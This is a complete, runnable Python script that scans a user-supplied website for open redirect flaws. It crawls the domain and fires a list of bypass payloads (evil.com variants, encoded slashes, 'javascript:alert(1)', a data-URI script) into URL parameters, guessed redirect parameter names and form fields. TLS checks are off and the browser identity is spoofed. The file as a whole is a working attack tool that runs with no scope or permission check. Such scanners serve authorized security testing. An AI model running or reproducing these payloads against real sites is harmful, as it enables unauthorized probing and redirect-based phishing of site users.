#!/usr/bin/env python3

import argparse
import requests
import sys
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, urlencode, parse_qs, urlunparse
from datetime import datetime
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "//evil.com/",
    "https://evil.com/",
    "\/\/evil.com",
    "/\/evil.com",
    "https:evil.com",
    "https://evil.com%2F",
    "https://evil.com%2F%2F",
    "%2F%2Fevil.com",
    "////evil.com",
    "https://evil.com@trusted.com",
    "https://trusted.com.evil.com",
    "javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "https://evil.com#",
    "https://evil.com?",
    "\thttps://evil.com",
    "\nhttps://evil.com",
]

# Common parameter names used for redirects
REDIRECT_PARAMS = [
    "redirect", "redirect_to", "redirect_url", "redirecturl", "redirectUri",
    "return", "returnTo", "return_to", "returnUrl", "return_url",
    "next", "next_url", "nextUrl",
    "url", "goto", "go", "link", "target",
    "destination", "dest", "location", "out",
    "continue", "forward", "ref", "referrer",
    "callback", "callback_url",
    "success_url", "failure_url",
    "login_url", "logout_url",
]


def get_arguments():
    parser = argparse.ArgumentParser(description="Scan for open redirect vulnerabilities")
    parser.add_argument("-u", "--url", dest="url", required=True,
                        help="Target URL (e.g. http://example.com)")
    parser.add_argument("--crawl", dest="crawl", action="store_true",
                        help="Crawl the site to discover more URLs")
    parser.add_argument("--depth", dest="depth", type=int, default=2,
                        help="Crawl depth (default: 2)")
    parser.add_argument("-o", "--output", dest="output", default=None,
                        help="Save results to a file")
    parser.add_argument("--timeout", dest="timeout", type=float, default=10.0,
                        help="Request timeout in seconds (default: 10)")
    return parser.parse_args()


def is_redirect_to_evil(response):
    """Check if the response redirected to evil.com or reflected the payload."""
    # Check redirect chain
    for r in response.history:
        location = r.headers.get("Location", "")
        if "evil.com" in location or location.startswith("//evil.com"):
            return location
    # Check final URL
    if "evil.com" in response.url:
        return response.url
    return None


def test_url_params(url, session, timeout):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    vulnerabilities = []

    # Test existing params
    for param in params:
        for payload in REDIRECT_PAYLOADS:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                response = session.get(test_url, timeout=timeout, verify=False, allow_redirects=True)
                hit = is_redirect_to_evil(response)
                if hit:
                    vulnerabilities.append({
                        "url": test_url,
                        "param": param,
                        "payload": payload,
                        "redirected_to": hit,
                        "type": "existing_param",
                    })
                    break
            except Exception:
                continue

    # Inject common redirect param names even if not in URL
    for param in REDIRECT_PARAMS:
        if param in params:
            continue
        for payload in REDIRECT_PAYLOADS[:5]:  # Test first 5 payloads for speed
            test_params = {param: payload}
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                response = session.get(test_url, timeout=timeout, verify=False, allow_redirects=True)
                hit = is_redirect_to_evil(response)
                if hit:
                    vulnerabilities.append({
                        "url": test_url,
                        "param": param,
                        "payload": payload,
                        "redirected_to": hit,
                        "type": "injected_param",
                    })
                    break
            except Exception:
                continue

    return vulnerabilities


def test_forms(url, session, timeout):
    vulnerabilities = []
    try:
        response = session.get(url, timeout=timeout, verify=False)
        soup = BeautifulSoup(response.content, "html.parser")
        forms = soup.find_all("form")
        for form in forms:
            action = form.attrs.get("action", "")
            method = form.attrs.get("method", "get").lower()
            target_url = urljoin(url, action) if action else url
            inputs = {}
            for tag in form.find_all(["input", "textarea"]):
                name = tag.attrs.get("name")
                if name:
                    inputs[name] = tag.attrs.get("value", "test")

            for name in inputs:
                if any(p in name.lower() for p in ["redirect", "return", "next", "url", "goto", "target"]):
                    for payload in REDIRECT_PAYLOADS[:5]:
                        data = dict(inputs)
                        data[name] = payload
                        try:
                            if method == "post":
                                r = session.post(target_url, data=data, timeout=timeout, verify=False)
                            else:
                                r = session.get(target_url, params=data, timeout=timeout, verify=False)
                            hit = is_redirect_to_evil(r)
                            if hit:
                                vulnerabilities.append({
                                    "url": target_url,
                                    "param": name,
                                    "payload": payload,
                                    "redirected_to": hit,
                                    "type": f"form_{method}",
                                })
                                break
                        except Exception:
                            continue
    except Exception:
        pass
    return vulnerabilities


def crawl(base_url, session, depth, timeout):
    visited = set()
    to_visit = {base_url}
    base_domain = urlparse(base_url).netloc
    for _ in range(depth):
        next_level = set()
        for url in to_visit:
            if url in visited:
                continue
            visited.add(url)
            try:
                r = session.get(url, timeout=timeout, verify=False)
                soup = BeautifulSoup(r.content, "html.parser")
                for tag in soup.find_all("a", href=True):
                    link = urljoin(url, tag["href"])
                    if urlparse(link).netloc == base_domain and link not in visited:
                        next_level.add(link)
            except Exception:
                continue
        to_visit = next_level
    return visited


if __name__ == "__main__":
    options = get_arguments()

    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0"

    print(f"\n{'='*65}")
    print(f"  Open Redirect Scanner")
    print(f"  Target  : {options.url}")
    print(f"  Started : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"{'='*65}\n")

    urls_to_test = {options.url}
    if options.crawl:
        print(f"[*] Crawling {options.url} (depth={options.depth})...")
        urls_to_test = crawl(options.url, session, options.depth, options.timeout)
        print(f"[*] Found {len(urls_to_test)} URL(s) to test.\n")

    all_vulnerabilities = []

    for url in urls_to_test:
        print(f"[*] Testing: {url}")
        vulns = test_url_params(url, session, options.timeout)
        vulns += test_forms(url, session, options.timeout)
        for v in vulns:
            print(f"  [!] OPEN REDIRECT ({v['type']})")
            print(f"      Param      : {v['param']}")
            print(f"      Payload    : {v['payload']}")
            print(f"      Redirected : {v['redirected_to']}")
        all_vulnerabilities.extend(vulns)

    print(f"\n{'='*65}")
    print(f"  Scan complete. {len(all_vulnerabilities)} open redirect(s) found.")
    print(f"  Finished: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"{'='*65}\n")

    if options.output and all_vulnerabilities:
        with open(options.output, "w") as f:
            for v in all_vulnerabilities:
                f.write(str(v) + "\n")
        print(f"[+] Results saved to {options.output}")
